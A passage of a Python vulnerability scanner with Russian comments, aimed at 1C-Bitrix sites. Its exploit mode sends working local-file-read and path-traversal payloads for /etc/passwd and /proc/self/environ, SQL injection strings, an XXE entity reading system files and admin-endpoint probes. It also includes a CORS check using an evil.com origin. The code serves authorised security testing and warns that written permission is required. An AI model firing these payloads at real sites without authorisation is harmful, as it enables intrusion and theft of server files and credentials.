        
        files_to_read = [
            ('/etc/passwd', 'Unix passwd'),
            ('/etc/hosts', 'Hosts file'),
            ('/proc/self/environ', 'Process environment'),
            ('/proc/version', 'Kernel version'),
            ('file:///etc/passwd', 'Unix passwd (file://)'),
            ('../../../../../../../etc/passwd', 'Path traversal'),
            ('....//....//....//etc/passwd', 'Path traversal bypass'),
        ]
        
        for file_path, desc in files_to_read:
            payloads = [
                {'action': 'loadurl', 'url': file_path},
                {'action': 'load_url', 'url': file_path},
                {'bxu_action': 'uploadfile', 'url': file_path},
            ]
            
            for payload in payloads:
                try:
                    r = self.client.post(lfi_url, data=payload)
                    if r and r.status_code == 200:
                        body = r.text
                        
                        # Проверяем признаки /etc/passwd
                        if 'root:' in body or 'nobody:' in body or '/bin/bash' in body or '/bin/sh' in body:
                            result = {
                                'file': file_path,
                                'desc': desc,
                                'content': body[:500]
                            }
                            exploit_results['file_read'].append(result)
                            log_ok(f"  ✓ {desc}")
                            log_warn(f"    → Файл прочитан!")
                            
                            # Показываем первые строки
                            lines = body.split('\n')[:5]
                            for line in lines:
                                log_gray(f"    {line}")
                            
                            self.result.add(Finding(
                                title=f"Local File Read: {desc}",
                                severity=Severity.CRITICAL,
                                url=lfi_url,
                                description=f"Удалось прочитать локальный файл: {file_path}",
                                evidence=body[:300],
                                recommendation="Немедленно обновить Bitrix и закрыть уязвимый эндпоинт!"
                            ))
                            break
                except:
                    pass
        
        # 5. Information Disclosure через admin endpoints
        log_info("\n5. Info Leak: Проверка открытых админ-эндпоинтов...")
        
        info_endpoints = [
            ('bitrix/admin/phpinfo.php', 'PHPInfo'),
            ('bitrix/admin/main_controller.php', 'Main Controller'),
        ]
        
        for path, desc in info_endpoints:
            url = urljoin(self.target, path)
            try:
                r = self.client.get(url)
                if r and r.status_code == 200:
                    body = r.text
                    
                    # PHPInfo
                    if 'PHP Version' in body or 'phpinfo()' in body:
                        # Извлекаем интересную информацию
                        info = {}
                        
                        # PHP Version
                        match = re.search(r'PHP Version[^\d]*(\d+\.\d+\.\d+)', body)
                        if match:
                            info['php_version'] = match.group(1)
                        
                        # Document Root
                        match = re.search(r'DOCUMENT_ROOT[^<]*<[^>]*>([^<]+)', body)
                        if match:
                            info['document_root'] = match.group(1).strip()
                        
                        # Server Software
                        match = re.search(r'SERVER_SOFTWARE[^<]*<[^>]*>([^<]+)', body)
                        if match:
                            info['server'] = match.group(1).strip()
                        
                        # DB credentials (если есть)
                        if 'mysql' in body.lower():
                            info['mysql_enabled'] = True
                        
                        result = {
                            'endpoint': path,
                            'desc': desc,
                            'info': info
                        }
                        exploit_results['info_leak'].append(result)
                        
                        log_ok(f"  ✓ {desc} - доступен")
                        for k, v in info.items():
                            log_warn(f"    → {k}: {v}")
                        
                        self.result.add(Finding(
                            title=f"Information Disclosure: {desc}",
                            severity=Severity.HIGH,
                            url=url,
                            description="Раскрытие конфигурации сервера",
                            evidence=str(info),
                            recommendation="Удалить или закрыть доступ к phpinfo"
                        ))
                    
                    # Main Controller - пробуем получить данные
                    elif 'main_controller' in path:
                        test_actions = [
                            {'action': 'get_theme_list'},
                            {'action': 'grid_data', 'grid_id': 'tbl_user_admin'},
                            {'table_id': 'tbl_user', 'action': 'edit'},
                        ]
                        
                        for action in test_actions:
                            try:
                                r2 = self.client.post(url, data=action)
                                if r2 and r2.status_code == 200 and len(r2.text) > 50:
                                    if 'error' not in r2.text.lower():
                                        result = {
                                            'endpoint': path,
                                            'action': action,
                                            'response': r2.text[:300]
                                        }
                                        exploit_results['info_leak'].append(result)
                                        log_ok(f"  ✓ Main Controller - action {action.get('action', 'unknown')}")
                                        log_gray(f"    {r2.text[:150]}...")
                            except:
                                pass
            except:
                pass
        
        # 6. SQL Injection проверка
        log_info("\n6. SQLi: Проверка SQL инъекций...")
        
        sqli_endpoints = [
            # Классические точки
            {
                'url': 'bitrix/components/bitrix/news.list/templates/.default/result_modifier.php',
                'params': {'IBLOCK_ID': "1' AND SLEEP(3)--"},
                'method': 'GET',
                'name': 'news.list SQLi'
            },
            {
                'url': 'bitrix/admin/user_edit.php',
                'params': {'ID': "1' OR '1'='1"},
                'method': 'GET',
                'name': 'user_edit SQLi'
            },
            {
                'url': 'bitrix/tools/catalog_export/yandex_detail.php',
                'params': {'IBLOCK_ID': "1 UNION SELECT 1,2,3,user(),5--"},
                'method': 'GET',
                'name': 'catalog_export SQLi'
            },
        ]
        
        for sqli in sqli_endpoints:
            url = urljoin(self.target, sqli['url'])
            try:
                if sqli['method'] == 'GET':
                    r = self.client.get(url, params=sqli['params'])
                else:
                    r = self.client.post(url, data=sqli['params'])
                
                if r and r.status_code == 200:
                    body = r.text.lower()
                    # Признаки SQLi
                    sqli_indicators = [
                        'sql syntax', 'mysql_fetch', 'warning', 'error in your sql',
                        'unclosed quotation', 'odbc_', 'oracle error',
                        'postgresql', 'sqlite_', 'microsoft sql'
                    ]
                    
                    if any(ind in body for ind in sqli_indicators):
                        log_ok(f"  ✓ {sqli['name']} - SQL ошибка в ответе!")
                        exploit_results['sqli'] = exploit_results.get('sqli', [])
                        exploit_results['sqli'].append({
                            'endpoint': sqli['url'],
                            'name': sqli['name'],
                            'evidence': body[:200]
                        })
                        
                        self.result.add(Finding(
                            title=f"SQL Injection: {sqli['name']}",
                            severity=Severity.CRITICAL,
                            url=url,
                            description="SQL ошибка в ответе указывает на возможную инъекцию",
                            evidence=body[:200],
                            recommendation="Проверить параметризацию запросов"
                        ))
            except:
                pass
        
        # 7. XXE через REST API
        log_info("\n7. XXE: Проверка XML External Entity...")
        
        xxe_payload = '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<request>
  <data>&xxe;</data>
</request>'''
        
        xxe_endpoints = [
            'bitrix/services/rest/',
            'bitrix/tools/bizproc_wf_import.php',
            'bitrix/tools/import_1c/',
        ]
        
        for endpoint in xxe_endpoints:
            url = urljoin(self.target, endpoint)
            try:
                r = self.client.post(url, data=xxe_payload, headers={'Content-Type': 'application/xml'})
                if r and r.status_code == 200:
                    if 'root:' in r.text or '/bin/bash' in r.text:
                        log_ok(f"  ✓ XXE в {endpoint}!")
                        exploit_results['xxe'] = True
                        
                        self.result.add(Finding(
                            title=f"XXE: {endpoint}",
                            severity=Severity.CRITICAL,
                            url=url,
                            description="XML External Entity позволяет читать файлы",
                            evidence=r.text[:300],
                            recommendation="Отключить внешние entity в XML парсере"
                        ))
            except:
                pass
        
        # 8. Deserialization
        log_info("\n8. Deserialization: Проверка небезопасной десериализации...")
        
        # PHP serialized payload (безобидный, просто проверка парсинга)
        deser_payload = 'a:1:{s:4:"test";s:5:"value";}'
        
        deser_endpoints = [
            ('bitrix/admin/restore.php', {'data': deser_payload}),
            ('bitrix/tools/spread.php', {'text': deser_payload}),
            ('bitrix/services/main/ajax.php', {'sessid': self.sessid or '', 'data': deser_payload}),
        ]
        
        for endpoint, data in deser_endpoints:
            url = urljoin(self.target, endpoint)
            try:
                r = self.client.post(url, data=data)
                if r and r.status_code == 200:
                    body = r.text.lower()
                    # Признаки парсинга serialized данных
                    if 'unserialize' in body or 'wakeup' in body or 'destruct' in body:
                        log_ok(f"  ✓ Десериализация в {endpoint}")
                        exploit_results['deser'] = True
            except:
                pass
        
        # 9. Path Traversal
        log_info("\n9. Path Traversal: Проверка обхода пути...")
        
        traversal_tests = [
            ('bitrix/tools/catalog_export/yandex_detail.php', {'filename': '../../../../etc/passwd'}),
            ('bitrix/admin/fileman_file_view.php', {'path': '/etc/passwd'}),
            ('bitrix/admin/fileman_file_view.php', {'path': '..\\..\\..\\..\\..\\..\\etc\\passwd'}),
            ('bitrix/tools/file_input.php', {'path': '....//....//....//etc/passwd'}),
        ]
        
        for endpoint, params in traversal_tests:
            url = urljoin(self.target, endpoint)
            try:
                r = self.client.get(url, params=params)
                if r and r.status_code == 200:
                    if 'root:' in r.text or '/bin/bash' in r.text:
                        log_ok(f"  ✓ Path Traversal в {endpoint}!")
                        exploit_results['file_read'].append({
                            'endpoint': endpoint,
                            'file': '/etc/passwd',
                            'method': 'path_traversal'
                        })
                        
                        self.result.add(Finding(
                            title=f"Path Traversal: {endpoint}",
                            severity=Severity.CRITICAL,
                            url=url,
                            description="Обход пути позволяет читать системные файлы",
                            evidence=r.text[:200],
                            recommendation="Валидировать и нормализовать пути"
                        ))
            except:
                pass
        
        # 10. Brute-force admin login (только проверка формы)
        log_info("\n10. Auth: Проверка защиты от брутфорса...")
        
        admin_url = urljoin(self.target, 'bitrix/admin/')
        try:
            r = self.client.get(admin_url)
            if r and r.status_code == 200:
                body = r.text.lower()
                
                # Проверяем наличие CAPTCHA
                has_captcha = 'captcha' in body or 'recaptcha' in body
                # Проверяем rate limiting headers
                has_rate_limit = 'x-ratelimit' in str(r.headers).lower() or 'retry-after' in r.headers
                
                if not has_captcha and not has_rate_limit:
                    log_warn(f"  ⚠ Нет CAPTCHA и rate limiting на /bitrix/admin/")
                    exploit_results['weak_auth'] = True
                    
                    self.result.add(Finding(
                        title="Weak Auth Protection",
                        severity=Severity.MEDIUM,
                        url=admin_url,
                        description="Отсутствует CAPTCHA и rate limiting",
                        recommendation="Добавить CAPTCHA и ограничение попыток входа"
                    ))
                else:
                    log_ok(f"  ✓ Защита авторизации присутствует")
        except:
            pass
        
        # 11. CORS misconfiguration  
        log_info("\n11. CORS: Проверка конфигурации...")
        
        cors_test_origins = [
            'https://evil.com',
            'null',
            'https://bitrix.evil.com',
        ]
        
        for origin in cors_test_origins:
            try:
                r = self.client.get(
                    urljoin(self.target, 'bitrix/services/main/ajax.php'),
                    headers={'Origin': origin}
                )
                if r:
                    acao = r.headers.get('Access-Control-Allow-Origin', '')
                    acac = r.headers.get('Access-Control-Allow-Credentials', '')
                    
                    if acao == '*' or acao == origin:
                        log_warn(f"  ⚠ CORS позволяет {origin}")
                        if acac.lower() == 'true':
                            log_warn(f"    + Allow-Credentials: true - ОПАСНО!")
                            
                            self.result.add(Finding(
                                title="CORS Misconfiguration",
                                severity=Severity.HIGH,
                                url=urljoin(self.target, 'bitrix/services/main/ajax.php'),
                                description=f"CORS разрешает origin {origin} с credentials",
                                evidence=f"ACAO: {acao}, ACAC: {acac}",
                                recommendation="Настроить whitelist доменов для CORS"
                            ))
                        break
            except:
                pass
        
        # Итоги эксплуатации
        log_header("РЕЗУЛЬТАТЫ ЭКСПЛУАТАЦИИ")
        
        total_findings = (
            len(exploit_results['ssrf_internal']) +
            len(exploit_results['ssrf_cloud']) +
            len(exploit_results['file_read']) +
            len(exploit_results['info_leak']) +
            len(exploit_results.get('sqli', [])) +
            (1 if exploit_results['rce_confirmed'] else 0) +
            (1 if exploit_results.get('xxe') else 0) +
            (1 if exploit_results.get('deser') else 0) +
            (1 if exploit_results.get('weak_auth') else 0)
        )
        
        def status_icon(val):
            if isinstance(val, list):
                return f"{Colors.FAIL}✓ {len(val)}{Colors.ENDC}" if val else "—"
            return f"{Colors.FAIL}✓{Colors.ENDC}" if val else "—"
        
        print(f"""
{Colors.BOLD}Результаты эксплуатации:{Colors.ENDC}
  ┌─────────────────────────────────────────────────────┐
  │ SSRF Internal hosts:  {len(exploit_results['ssrf_internal']):<5}                        │
  │ SSRF Cloud metadata:  {len(exploit_results['ssrf_cloud']):<5}                        │
  │ RCE подтверждён:      {status_icon(exploit_results['rce_confirmed']):<20}        │
  │ LFI/Path Traversal:   {len(exploit_results['file_read']):<5}                        │
  │ SQLi:                 {status_icon(exploit_results.get('sqli', [])):<20}        │
  │ XXE:                  {status_icon(exploit_results.get('xxe')):<20}        │
  │ Deserialization:      {status_icon(exploit_results.get('deser')):<20}        │
  │ Weak Auth:            {status_icon(exploit_results.get('weak_auth')):<20}        │
  │ Info leak:            {len(exploit_results['info_leak']):<5}                        │
  └─────────────────────────────────────────────────────┘
  
{Colors.BOLD}Всего подтверждённых эксплуатаций: {total_findings}{Colors.ENDC}
""")
        
        # Критические алерты
        alerts = []
        if exploit_results['rce_confirmed']:
            alerts.append(("RCE ПОДТВЕРЖДЁН", "Полный контроль над сервером!"))
        if exploit_results['ssrf_cloud']:
            alerts.append(("Cloud Metadata", "Компрометация облака!"))
        if exploit_results['file_read']:
            alerts.append(("LFI/Path Traversal", "Чтение конфигов с паролями!"))
        if exploit_results.get('sqli'):
            alerts.append(("SQL Injection", "Доступ к базе данных!"))
        if exploit_results.get('xxe'):
            alerts.append(("XXE", "Чтение файлов через XML!"))
        
        if alerts:
            print(f"{Colors.FAIL}{'='*55}")
            print(f"⚠️  КРИТИЧЕСКИЕ УЯЗВИМОСТИ ПОДТВЕРЖДЕНЫ:")
            print(f"{'='*55}{Colors.ENDC}")
            for name, desc in alerts:
                print(f"{Colors.FAIL}  • {name}: {desc}{Colors.ENDC}")
        
        return exploit_results
    
    # ========================================================================
    # Модуль: Version Detection
    # ========================================================================
    def scan_version(self):
        """Определение версии Bitrix"""
        log_header("VERSION DETECTION / ОПРЕДЕЛЕНИЕ ВЕРСИИ")
        
        version_paths = [
            'bitrix/modules/main/classes/general/version.php',
            'bitrix/admin/update_system.php',
        ]
        
        for path in version_paths:
            url = urljoin(self.target, path)
            r = self.client.get(url)
            
            if r and r.status_code == 200:
                # Поиск версии
                patterns = [
                    r'SM_VERSION["\s:=\']+([0-9.]+)',
                    r'VERSION["\s:=\']+([0-9.]+)',
                    r'(\d+\.\d+\.\d+)',
                ]
                
                for pattern in patterns:
                    match = re.search(pattern, r.text)
                    if match:
                        self.result.bitrix_version = match.group(1)
                        log_ok(f"Версия Bitrix: {self.result.bitrix_version}")
                        return
        
        log_warn("Версию определить не удалось")
    
    # ========================================================================
    # Основной метод сканирования
    # ========================================================================
    def run_full_scan(self, modules: List[str] = None):
        """Запустить полное сканирование"""
        
        all_modules = {
            'version': self.scan_version,
            'admin': self.scan_admin_consoles,
            'rce': self.scan_rce_vectors,
            'ssrf': self.scan_ssrf,
            'files': self.scan_sensitive_files,
            'xss': self.scan_xss,
            'redirect': self.scan_open_redirect,
        }
        
        if modules:
            selected = {k: v for k, v in all_modules.items() if k in modules}
        else:
            selected = all_modules
        
        for name, func in selected.items():
            try:
                func()
            except Exception as e:
                log_fail(f"Ошибка в модуле {name}: {e}")
        
        self.result.end_time = datetime.datetime.now().isoformat()
        return self.result
    
    def print_summary(self):
        """Вывести итоговый отчёт"""
        log_header("ИТОГОВЫЙ ОТЧЁТ")
        
        stats = self.result.to_dict()['findings_by_severity']
        
        print(f"""
{Colors.BOLD}Цель:{Colors.ENDC} {self.target}
{Colors.BOLD}Версия Bitrix:{Colors.ENDC} {self.result.bitrix_version or 'не определена'}
{Colors.BOLD}Время сканирования:{Colors.ENDC} {self.result.start_time} - {self.result.end_time}

{Colors.BOLD}Найдено уязвимостей:{Colors.ENDC}
  {Colors.FAIL}CRITICAL: {stats['critical']}{Colors.ENDC}
  {Colors.WARNING}HIGH:     {stats['high']}{Colors.ENDC}
  {Colors.OKCYAN}MEDIUM:   {stats['medium']}{Colors.ENDC}
  {Colors.OKBLUE}LOW:      {stats['low']}{Colors.ENDC}
  INFO:     {stats['info']}
  
{Colors.BOLD}Всего: {len(self.result.findings)}{Colors.ENDC}
""")
        
        # Выводим критические находки
        critical = [f for f in self.result.findings if f.severity == Severity.CRITICAL]
        if critical:
            print(f"\n{Colors.FAIL}{Colors.BOLD}⚠️  КРИТИЧЕСКИЕ УЯЗВИМОСТИ:{Colors.ENDC}")
            for f in critical:
                print(f"  {Colors.FAIL}• {f.title}{Colors.ENDC}")
                print(f"    {f.url}")
                if f.recommendation:
                    print(f"    → {f.recommendation}")
    
    def save_report(self, filename: str):
        """Сохранить отчёт в JSON"""
        with open(filename, 'w', encoding='utf-8') as f:
            json.dump(self.result.to_dict(), f, ensure_ascii=False, indent=2)
        log_ok(f"Отчёт сохранён: {filename}")

# ============================================================================
# CLI
# ============================================================================
def main():
    print_banner()
    
    parser = argparse.ArgumentParser(
        description='Bitrix Security Scanner v2.0 - сканер уязвимостей 1C-Bitrix',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Примеры:
  %(prog)s -t https://example.com
  %(prog)s -t https://example.com -m admin rce
  %(prog)s -t https://example.com --oob https://your-burp-collaborator.com
  %(prog)s -t https://example.com -o report.json
        """
    )
    
    parser.add_argument('-t', '--target', required=True, help='URL цели (https://example.com)')
    parser.add_argument('-m', '--modules', nargs='+', 
                        choices=['version', 'admin', 'rce', 'ssrf', 'files', 'xss', 'redirect'],
                        help='Модули для запуска (по умолчанию все)')
    parser.add_argument('--exploit', action='store_true',
                        help='Режим эксплуатации (read-only): SSRF internal scan, cloud metadata, LFI')
    parser.add_argument('--oob', help='OOB сервер для SSRF тестов')
    parser.add_argument('--proxy', help='HTTP прокси (http://127.0.0.1:8080)')
    parser.add_argument('--timeout', type=int, default=15, help='Таймаут запросов (сек)')
    parser.add_argument('--threads', type=int, default=10, help='Количество потоков')
    parser.add_argument('-o', '--output', help='Файл для сохранения отчёта (JSON)')
    
    args = parser.parse_args()
    
    # Валидация URL
    if not args.target.startswith('http'):
        args.target = 'https://' + args.target
    
    # Инициализация
    client = HTTPClient(proxy=args.proxy, timeout=args.timeout, threads=args.threads)
    scanner = BitrixScanner(args.target, client, oob_server=args.oob)
    
    # Запуск сканирования
    log_info(f"Начинаем сканирование: {args.target}")
    result = scanner.run_full_scan(modules=args.modules)
    
    # Режим эксплуатации
    if args.exploit:
        print()
        log_warn("=" * 60)
        log_warn("ВНИМАНИЕ: Запуск режима эксплуатации!")
        log_warn("Все действия будут залогированы на целевом сервере!")
        log_warn("Убедитесь что у вас есть письменное разрешение!")
        log_warn("=" * 60)
        print()
        scanner.run_exploit()
    
    # Вывод результатов
    scanner.print_summary()
    
    # Сохранение отчёта
    if args.output:
        scanner.save_report(args.output)
    
    # Возврат кода ошибки если найдены критические уязвимости
    critical_count = len([f for f in result.findings if f.severity in [Severity.CRITICAL, Severity.HIGH]])
    sys.exit(1 if critical_count > 0 else 0)

if __name__ == '__main__':
    main()
